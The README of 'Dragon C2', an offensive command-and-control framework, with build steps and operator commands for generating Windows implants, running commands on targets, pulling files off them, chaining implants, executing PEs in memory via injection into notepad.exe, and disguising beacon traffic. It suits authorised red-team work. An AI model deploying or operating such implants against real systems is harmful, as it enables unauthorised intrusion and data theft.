<p align="center">
  <img src="gui/public/logo.png" width="200">
</p>

# Dragon C2

A command and control framework written in C for offensive security research.

Server and teamserver run on Linux. Client runs on Windows. Operator GUI is cross-platform (Windows, Linux, macOS). All traffic is encrypted with X25519 ECDH + ChaCha20-Poly1305.

> **Disclaimer:** This tool is for authorized security testing and educational purposes only. The author is not responsible for any misuse. Always get written permission before testing on systems you do not own.

## Screenshots

![Login](screenshots/login.png)
![Graph](screenshots/network.png)
![Terminal](screenshots/terminal.png)
![Profile](screenshots/profile.png)

## Features

- Multi-level client chaining (with mixed transports and different profiles)
- Transport support: TCP, HTTP, HTTPS, SMB, DNS
- HTTPS with TLS certificate pinning
- X25519 ECDH key exchange + ChaCha20-Poly1305 encryption
- Double encryption layer for sub-clients (end-to-end, parent cannot read payload)
- In-memory execution: native PE, BOF (COFF), .NET assemblies
- Interactive shell (cmd.exe) (in progress)
- File upload (server to client) and download (client to server) with chunking
- Client cross-compilation from the server console or the GUI
- Malleable profile for traffic customization (user-agent, paths, beacon timing, padding, pipe names, DNS domain, ecc)
- Automatic client reconnection on connection loss or server restart
- Cascade disconnection (terminating a parent also terminates all its children)
- Beacon-based health monitoring with configurable interval and jitter
- Go teamserver with REST API, JWT authentication, WebSocket event stream
- Tauri/React operator GUI with network map, integrated terminal, event log, payload generation, and profile editor
- MongoDB for session persistence (optional)

## Architecture

```
 +------------------+       REST / WS       +------------------+
 |   Operator GUI   | <------------------> |    Teamserver     |
 |  (Tauri/React)   |    JWT auth, HTTPS    |     (Go/Gin)     |
 +------------------+                       +--------+---------+
                                                     |
                                              Unix socket
                                                     |
                                            +--------+---------+
                                            |   Dragon Server  |
                                            |   (Linux / C)    |
                                            +--------+---------+
                                                     |
                                         TCP / HTTP / HTTPS / DNS
                                                     |
                                            +--------+---------+
                                            |  Level 1 Client  |
                                            |  (Windows / C)   |
                                            +--------+---------+
                                                     |
                                         TCP / HTTP / HTTPS / SMB
                                                     |
                                            +--------+---------+
                                            |  Level 2 Client  |
                                            |  (Windows / C)   |
                                            +--------+---------+
                                                     |
                                                   (...)
```

The GUI connects to the teamserver over HTTPS. The teamserver manages authentication, session storage, and communicates with the C2 server through a Unix domain socket. The C2 server handles all protocol logic, encryption, and client connections.

Each client can act as a relay for deeper clients. The server communicates end-to-end with every client regardless of depth. Parent nodes only see encrypted blobs and forward them without being able to read the content.

## Crypto

- **Key exchange:** X25519 ECDH with ephemeral client keys and a static server key
- **Encryption:** ChaCha20-Poly1305 IETF (AEAD) for every frame
- **KDF:** BLAKE2B (via libsodium crypto_generichash) to derive encryption key, base IV, and chain key
- **Nonce:** base_iv XOR monotonic counter (unique per frame)
- **Sub-clients:** double encryption layer. Inner layer is end-to-end between server and sub-client. Outer layer is between parent and child for transport security. Parent cannot decrypt the inner payload
- **TLS pinning:** HTTPS clients verify the server certificate SHA-256 hash at first connection

### Known crypto limitations (documented, not yet fixed)

- No server authentication (theoretical MitM on first connection)
- Server public key is static and hardcoded in the client

## Project structure

```
dragon/
  server/
    dragon_server.c        Main C2 server with operator console
    crypto_dragon.c/.h     Shared crypto functions
    control_socket.c/.h    Unix socket interface for teamserver bridge
    task_queue.c/.h        Async task queue
    transport.c/.h         Transport registry
    transport_tcp.c        TCP backend (Linux)
    transport_http.c       HTTP backend (Linux, OpenSSL)
    transport_https.c      HTTPS backend (Linux, OpenSSL)
    transport_dns.c        DNS backend (Linux)
    keygen.c               Key and certificate pin generator
    CMakeLists.txt         Server build
  client/
    client.c               Main client
    crypto_dragon.c/.h     Client-side crypto
    transport.c/.h         Transport registry
    transport_tcp.c        TCP backend (Windows, Winsock)
    transport_http.c       HTTP backend (Windows, WinHTTP)
    transport_https.c      HTTPS backend (Windows, WinHTTP + OpenSSL)
    transport_smb.c        SMB backend (Windows, named pipes)
    transport_dns.c        DNS backend (Windows)
    reflective_loader.c/.h Reflective PE loader (PIC shellcode)
    coff_loader.c/.h       BOF/COFF loader
    dotnet_exec.c/.h       .NET CLR hosting
    client_config.h.in     CMake config template
    CMakeLists.txt         Client cross-compile build
  teamserver/
    cmd/teamserver/main.go Entry point
    configs/teamserver.yaml   Configuration file
    internal/
      api/                 REST API handlers, router, middleware, WebSocket
      auth/                JWT authentication
      bridge/              Unix socket bridge to C2 server
      config/              YAML config loader
      hub/                 WebSocket event hub
      models/              Data models
      store/               MongoDB session store
  gui/
    src/
      api/client.ts        REST API client
      api/websocket.ts     WebSocket event client
      pages/Login.tsx       Login screen
      pages/Dashboard.tsx   Main dashboard layout
      components/
        Sidebar.tsx         Session list, listeners, actions
        Terminal.tsx         Interactive terminal per session
        NetworkMap.tsx       Visual graph of client hierarchy
        EventLog.tsx        Real-time event stream
        GenerateDialog.tsx  Payload generation form
        ListenerDialog.tsx  Server listener management
        RemoteListenerDialog.tsx  Client listener management
        ProfileEditor.tsx   Malleable profile editor
        SettingsDialog.tsx  GUI settings (output dir, server URL)
    src-tauri/             Tauri backend (Rust)
    package.json
    public/                Logo
  cmake/
    mingw-w64-toolchain.cmake   Cross-compilation toolchain
  deps/
    mingw64/               MinGW libraries (libsodium, OpenSSL)
  output/                  Generated client binaries
  malleable_profile.h      Profile parser (shared)
  padding.h                Packet padding functions (shared)
  profile.conf             Default malleable profile
  setup_deps.sh            Downloads and builds MinGW dependencies
  CONTRIBUTING
  LICENSE
  README.md
```

## Requirements

### Server (Linux)

- GCC
- CMake 3.20+
- libsodium
- OpenSSL 3.x
- MongoDB C driver (libmongoc + libbson)
- GNU readline

### Teamserver (Linux)

- Go 1.24+
- MongoDB server (optional, sessions persist without it but reconnection history is lost)

### GUI (Windows, Linux or macOS)

- Node.js 18+
- Rust toolchain (for Tauri)
- npm

### Client cross-compilation

- x86_64-w64-mingw32-gcc (MinGW-w64 cross-compiler)
- libsodium compiled for mingw64
- OpenSSL compiled for mingw64

## Setup

### 1. Install system packages

```bash
# Ubuntu / Debian
sudo apt update && sudo apt install -y \
    build-essential cmake ninja-build \
    libsodium-dev libmongoc-dev libreadline-dev libssl-dev \
    gcc-mingw-w64-x86-64 binutils-mingw-w64-x86-64 \
    xxd
```

### 2. Install MongoDB (optional)

```bash
# Ubuntu 22.04 / 24.04
# Follow the official MongoDB docs for your distro:
# https://www.mongodb.com/docs/manual/tutorial/install-mongodb-on-ubuntu/

# After install:
sudo systemctl start mongod
sudo systemctl enable mongod
```

MongoDB is used for session persistence. The teamserver works without it but will not retain session history across restarts.

### 3. Build the C2 server

```bash
cd dragon
cmake -S server -B server/build
cmake --build server/build
```

This produces two binaries in `server/build/`:

- `server` : the Dragon C2 server
- `keygen` : key and certificate generator

### 4. Generate TLS certificate

Required for HTTPS transport. The server uses this certificate for TLS connections with clients.

```bash
openssl req -x509 -newkey rsa:4096 \
    -keyout server.key -out server.crt \
    -days 365 -nodes -subj "/CN=dragon"
```

### 5. Generate keys

This creates the X25519 keypair and computes the TLS certificate pin. Run from the project root:

```bash
./server/build/keygen
```

Output files:

- `server_priv.bin` : server private key (keep this safe)
- `server_pub.h` : server public key + certificate pin (embedded in clients at compile time)

### 6. Install MinGW dependencies

Required for cross-compiling Windows clients from Linux:

```bash
./setup_deps.sh
```

This downloads libsodium for MinGW and compiles OpenSSL for MinGW. Takes about 5 minutes. Libraries go into `deps/mingw64/`.

### 7. Build the teamserver

```bash
cd teamserver
go build -o teamserver ./cmd/teamserver
```

### 8. Configure the teamserver

Edit `teamserver/configs/teamserver.yaml`:

```yaml
server:
  host: 0.0.0.0
  port: 40056

c2:
  binary: server/build/server
  socket: /tmp/dragon.sock

mongodb:
  uri: mongodb://localhost:27017
  database: dragon
  collection: sessions

auth:
  secret: change-this-to-a-random-string
  token_hours: 24

operators:
  - username: admin
    password: changeme
    role: admin
```

Change `auth.secret` to a random string. Add operator accounts as needed.

### 9. Start the teamserver

```bash
cd dragon
./teamserver/teamserver -config teamserver/configs/teamserver.yaml
```

The teamserver automatically spawns the C2 server binary, connects to it via the Unix socket, and starts the REST API. It must be started from the project root so it can find `server_priv.bin`, `server_pub.h`, `client/`, and `cmake/`.

### 10. Build the GUI

```bash
cd gui
npm install
npm run tauri build
```

The compiled application is in `gui/src-tauri/target/release/`. You can also run it in development mode with `npm run tauri dev`.

## Install the teamserver as a systemd service

Create the service file:

```bash
sudo nano /etc/systemd/system/dragon-teamserver.service
```

```ini
[Unit]
Description=Dragon C2 Teamserver
After=network.target mongod.service

[Service]
Type=simple
User=dragon
Group=dragon
WorkingDirectory=/opt/dragon
ExecStart=/opt/dragon/teamserver/teamserver -config /opt/dragon/teamserver/configs/teamserver.yaml
Restart=on-failure
RestartSec=5
LimitNOFILE=65535

[Install]
WantedBy=multi-user.target
```

Then enable and start the service:

```bash
# Create a dedicated user
sudo useradd -r -s /bin/false dragon

# Copy the project to /opt/dragon (or wherever you prefer)
sudo cp -r dragon /opt/dragon
sudo chown -R dragon:dragon /opt/dragon

# Enable and start
sudo systemctl daemon-reload
sudo systemctl enable dragon-teamserver
sudo systemctl start dragon-teamserver

# Check status
sudo systemctl status dragon-teamserver

# View logs
sudo journalctl -u dragon-teamserver -f
```

## Using the GUI

### Login

Launch the GUI application and enter:

- **Teamserver** : the teamserver URL (e.g. `http://ip:40056`)
- **Username / Password** : operator credentials from `teamserver.yaml`

### Dashboard

After login, the dashboard shows:

- **Sidebar** (left): active sessions, server listeners, and action buttons
- **Network map** (center): visual graph of the client hierarchy with the server as root node. Click a node to open its terminal
- **Terminal** (bottom): interactive command terminal for the selected session. Supports tab-completion for common commands
- **Event log** : real-time stream of all C2 events (new sessions, command output, disconnections, errors)

### Listeners

Click the **+** button next to "Listeners" in the sidebar to create a new server listener. Select the protocol (TCP, HTTP, HTTPS, DNS) and port.

### Generate a payload

Click the **Generate** button in the sidebar. Fill in:

- **Transport** : TCP, HTTP, HTTPS, DNS, or SMB
- **Level** : 1 for direct connection, 2+ for sub-clients
- **IP / Port** : address the client will connect to
- **Parent** : for level 2+, select the parent session

The generated executable is downloaded to the output directory configured in Settings. If running in Tauri, the file is saved directly to the local filesystem. Otherwise, the browser download dialog is used.

### Terminal commands

Click a session in the sidebar or on the network map to open its terminal. Type commands directly:

```
whoami
ipconfig /all
dir C:\Users
```

The terminal also supports:

- `execmem <local_path> [args]` : reads a PE from the operator's local machine and executes it in memory on the target. The file path refers to the machine where the GUI is running
- Tab completion for common Windows commands

### Remote listeners

Right-click a session or use the listener button in the terminal to start a listener on a client. This allows level 2+ clients to connect through it.

### Disconnect / Remove

- **Disconnect** : sends a disconnect signal to the client and all its children. The client process terminates. Cascade: all sub-clients are disconnected bottom-up
- **Remove** : same as disconnect, then removes the session from the list

### Profile editor

Click the profile icon in the sidebar to open the malleable profile editor. Changes apply to newly generated payloads. Fields include beacon interval, jitter, HTTP paths, user-agent, SMB pipe name, DNS domain, and packet padding range.

### Settings

Click the gear icon to configure:

- **Output directory** : where generated payloads are saved on the operator's machine
- **Server URL** : teamserver address (can be changed without restarting the GUI)

## Console usage (without GUI)

The C2 server also has a built-in console for direct interaction without the teamserver or GUI.

### Start a listener

```
Dragon: start https 8080
```

Supported protocols: `tcp`, `http`, `https`, `dns`

### Generate a client

Level 1 client (connects directly to server):

```
Dragon: generate https 1 192.168.1.100 8080
```

Level 2 client (connects through a level 1 client):

```
Dragon: generate smb 2 192.168.1.50 445
```

With custom beacon interval (default is 20 seconds):

```
Dragon: generate https 1 192.168.1.100 8080 60
```

The generated `.exe` is in `output/`.

### Interact with clients

```
Dragon: clients                                     # list connected clients
Dragon: send 8080 1 <client_id> whoami              # run a command
Dragon: shell 8080 1 <client_id>                    # interactive shell
Dragon: uploads 8080 1 <id> /tmp/file.exe C:\file.exe     # upload file
Dragon: downloads 8080 1 <id> C:\file.txt /tmp/file.txt   # download file
Dragon: execmem 8080 1 <id> /tmp/tool.exe                 # execute PE in memory
Dragon: execmem 8080 1 <id> /tmp/tool.exe --flag value    # with arguments
```

### Client listeners and chaining

```
Dragon: stlistener 8080 1 <id> 4447 https     # start listener on client
Dragon: stop_listener 8080 1 <id> 4447        # stop client listener
Dragon: listlisteners 8080 1 <id>             # list client listeners
Dragon: listroutes 8080 1 <id>                # list client routes
```

### Client management

```
Dragon: disconnect_client <client_id>          # disconnect + cascade children
Dragon: remove_client <client_id>              # disconnect + remove from list
```

### Server listeners

```
Dragon: list                                   # list server listeners
Dragon: stop 8080                              # stop a server listener
```

### All commands

```
Dragon: help
```

## Malleable profile

The file `profile.conf` in the project root controls traffic behavior and is read at server startup. Settings are embedded into clients at generation time.

```
# Beacon behavior
beacon_interval_s = 20          # seconds between beacons
jitter_pct = 20                 # randomize interval by this percentage
reconnect_delay_ms = 5000       # delay before reconnection attempt

# HTTP / HTTPS
http_user_agent = Mozilla/5.0 (Windows NT 10.0; Win64; x64) ...
http_content_type = application/octet-stream
http_path_data = /api/update          # data exchange endpoint
http_path_hs = /api/status            # handshake endpoint
http_extra_headers =                  # additional HTTP headers

# SMB
smb_pipe_name = svcpipe               # named pipe name

# DNS
dns_domain = updates.example.com       # DNS tunnel domain
dns_poll_ms = 3000                     # polling interval for DNS

# Packet padding
pkt_pad_min = 64                       # minimum random padding bytes
pkt_pad_max = 512                      # maximum random padding bytes
```

## Multi-level chaining example

This example sets up a 3-level chain: Server -> Client A (HTTPS) -> Client B (SMB) -> Client C (TCP)

```
# 1. Start HTTPS listener on the server
Dragon: start https 8080

# 2. Generate and deploy Client A (level 1, HTTPS)
Dragon: generate https 1 10.0.0.1 8080

# 3. After Client A connects, start an SMB listener on it
Dragon: stlistener 8080 1 <clientA_id> 445 smb

# 4. Generate Client B (level 2, SMB, connects to Client A)
Dragon: generate smb 2 10.0.0.50 445

# 5. After Client B connects, start a TCP listener on it
Dragon: stlistener 8080 2 <clientB_id> 5555 tcp

# 6. Generate Client C (level 3, TCP, connects to Client B)
Dragon: generate tcp 3 10.0.0.75 5555

# 7. Send a command to Client C (routed through A and B)
Dragon: send 8080 3 <clientC_id> ipconfig
```

All commands to Client C are encrypted end-to-end. Client A and Client B relay the packets but cannot read the payload.

## Reconnection

Clients automatically reconnect to the server or parent when the connection drops. This covers:

- Server restart
- Client network interruption
- Parent client restart

The reconnection delay is configurable via `reconnect_delay_ms` in the malleable profile. On reconnection, the client performs a new handshake and resumes operation with a fresh encryption session. The server identifies the returning client by its ID and restores the session state.

Supported on all transports: TCP, HTTP, HTTPS, SMB, DNS.

## In-memory execution

The `execmem` command supports three types of payloads:

- **Native PE** (.exe): executed via a reflective loader in a sacrificial notepad.exe process. The loader maps PE sections, applies relocations, resolves imports, and calls the entry point. stdout/stderr are captured via pipes and sent back as command output
- **BOF / COFF** (.o): Beacon Object Files are loaded directly into the client process memory. The COFF loader resolves symbols, handles relocations, and executes the entry point
- **.NET assembly** (.exe/.dll): executed via CLR hosting. The .NET runtime is initialized in the client process, the assembly is loaded from memory, and the entry point is invoked

The file type is detected automatically based on the PE header. When using the GUI, the file path refers to the operator's local machine (the machine running the GUI), not the teamserver.

## Beacon and health monitoring

The server monitors client health based on the configured beacon interval. The timeout scales with the client's level in the chain. Clients that exceed their timeout are marked as dead.

- On TCP and SMB: the client sends a periodic beacon (opcode 0x01) every BEACON_INTERVAL seconds
- On HTTP, HTTPS, and DNS: the client sends a periodic beacon via the transport-specific polling mechanism

The beacon interval is configurable per client at generation time (default: 20 seconds). Jitter adds randomness to the interval to avoid predictable traffic patterns.

## Protocol

### Packet format

Every packet is a fixed 2048-byte `PACKET_DRAGON` struct, encrypted into a 2064-byte frame (2048 + 16 byte Poly1305 tag).

```
| opcode (6B) | payload_size (2B) | target_level (1B) | target_id (41B) | payload (1998B) |
```

### Opcodes

```
0x00  Init / ID exchange         0x0B  Start listener (on client)
0x01  Beacon                     0x0C  Stop listener (on client)
0x02  Command exec / output      0x0D  Register sub-client (routing)
0x03  Shell start                0x0E  Request listener list
0x04  Disconnect                 0x0F  Request route list
0x05  Shell data                 0x10  Handshake pubkey relay
0x06  Shell end                  0x11  Handshake ACK
0x07  DLL inject [LEGACY]        0x12  Client ID assignment
0x14  File download request      0x13  Handshake confirm
0x15  File download chunk        0x17  File upload start
0x16  File download end          0x18  File upload chunk
0x1A  File upload ACK            0x19  File upload end
0x1B  Exec memory start          0x1C  Exec memory PE chunk
0x1D  Exec memory args           0x50  Profile data
```

Download = client sends file to server. Upload = server sends file to client.

## Reflective loader

The client executes native PEs in memory without writing to disk:

1. Server sends the PE binary in chunks to the client
2. Client spawns a suspended notepad.exe as a sacrificial process
3. Client writes the raw PE into the sacrificial process memory
4. Client writes a position-independent reflective loader (shellcode) into the process
5. The loader maps PE sections, applies relocations, resolves imports, and calls the entry point
6. stdout is captured via a pipe and sent back to the server as command output
7. The sacrificial process is terminated when done

The reflective loader is compiled as PIC (position-independent code) with stack protector disabled, extracted as raw shellcode via objcopy, and embedded in the client as a byte array.

## Building the client manually

If you prefer to build the client without the server's `generate` command:

```bash
# Copy server_pub.h to client directory
cp server_pub.h client/

# Configure
cmake -S client -B output/build \
    -DCMAKE_TOOLCHAIN_FILE=cmake/mingw-w64-toolchain.cmake \
    -DCLIENT_LEVEL=1 \
    -DSERVER_IP=192.168.1.100 \
    -DSERVER_PORT=8080 \
    -DUPSTREAM_TRANSPORT=https \
    -DBEACON_INTERVAL=20

# Build
cmake --build output/build
```

The output is `output/build/client.exe`. It is statically linked and has no external dependencies beyond standard Windows DLLs.

## Releases

Pre-built GUI binaries for Windows are available in the Releases section. The GUI is a standalone application that connects to any Dragon teamserver instance.

Client binaries are not distributed in releases because they are compiled per-target with embedded keys, IP, port, and transport configuration.

## TODO

- [ ] SOCKS5 proxy support
- [ ] Transports for IoT devices
- [ ] Linux client
- [ ] Server authentication (prevent MitM on first connection)
- [ ] Evasion kit

## Author

Giovanni - Cybersecurity Professional

## Status

The core features are stable and tested on multi-level chains with mixed transports. The teamserver and GUI are functional for daily use. Check the TODO list and CONTRIBUTING file if you want to help.

Bug reports, feature ideas, and pull requests are all welcome. Every contribution helps the project grow. Thanks to everyone who takes the time to look at this project, test it, or contribute in any way.

## License

This project is licensed under the GNU General Public License v3.0. See [LICENSE](https://claude.ai/chat/LICENSE) for details.